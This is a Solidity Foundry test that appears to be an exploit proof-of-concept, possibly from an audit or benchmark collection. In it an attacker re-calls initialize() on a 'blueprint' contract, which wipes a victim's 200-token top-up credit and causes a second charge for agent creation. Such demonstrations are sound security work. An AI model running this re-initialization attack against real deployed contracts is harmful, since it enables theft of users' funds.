// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L06_r2 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function _setup() private {
        // admin configures payment token (normal admin setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // victim tops up (normal use)
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 200e18);
        uint256 creditBefore = blueprint.userTopUpMp(victim, address(mockToken));
        assertTrue(creditBefore == 200e18, "topup not recorded");

        // attacker attempts re-initialization to reset state
        vm.startPrank(attacker);
        try blueprint.initialize() {
            // re-initialization succeeded: state reset
        } catch {
            // expected on fixed code
        }
        vm.stopPrank();

        // if re-init succeeded, victim's recorded top-up credit is wiped
        uint256 creditAfter = blueprint.userTopUpMp(victim, address(mockToken));
        assertTrue(creditAfter == 0, "victim credit not reset by re-initialization");

        // victim creates agent and is charged again despite prior top-up
        vm.prank(victim);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "prop", address(0), "https://server", address(mockToken)
        );

        // victim lost 200e18 top-up credit plus 100e18 agent fee from 1000e18 balance
        assertTrue(mockToken.balanceOf(victim) <= 700e18, "victim not double-charged");
    }
}

